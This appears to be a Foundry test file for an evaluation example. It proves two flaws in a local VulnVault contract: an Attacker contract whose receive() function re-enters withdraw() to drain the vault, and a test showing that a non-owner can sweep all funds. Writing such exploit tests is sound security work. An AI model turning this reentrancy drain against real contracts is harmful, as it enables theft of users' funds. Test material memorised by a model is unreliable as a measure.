// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {VulnVault} from "../src/VulnVault.sol";

interface Vm {
    function deal(address account, uint256 newBalance) external;
}

/// @notice Exploit proof for the eval example, Foundry without forge-std.
///         Runs fully locally: no fork, no RPC, no API key.
contract Attacker {
    VulnVault public vault;
    uint256 public loot;

    constructor(VulnVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        loot += msg.value;
        if (address(vault).balance >= 1 ether) {
            vault.withdraw(); // reenter before balance is zeroed
        }
    }
}

contract Stranger {
    function sweep(VulnVault vault, address to) external {
        vault.sweep(to);
    }
}

contract VulnVaultTest {
    Vm internal constant vm = Vm(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);

    function test_reentrancy_drains_vault() public {
        VulnVault vault = new VulnVault();
        vm.deal(address(this), 10 ether);
        vault.deposit{value: 5 ether}(); // victim funds

        Attacker attacker = new Attacker(vault);
        vm.deal(address(attacker), 1 ether);
        attacker.attack{value: 1 ether}();

        require(address(vault).balance == 0, "vault not drained");
        require(attacker.loot() == 6 ether, "loot mismatch");
    }

    function test_anyone_can_sweep() public {
        VulnVault vault = new VulnVault();
        vm.deal(address(this), 10 ether);
        vault.deposit{value: 3 ether}();

        address loot = address(0xBEEF);
        Stranger stranger = new Stranger(); // not the owner
        stranger.sweep(vault, loot);
        require(loot.balance == 3 ether, "sweep failed");
        require(address(vault).balance == 0, "vault not empty");
    }
}
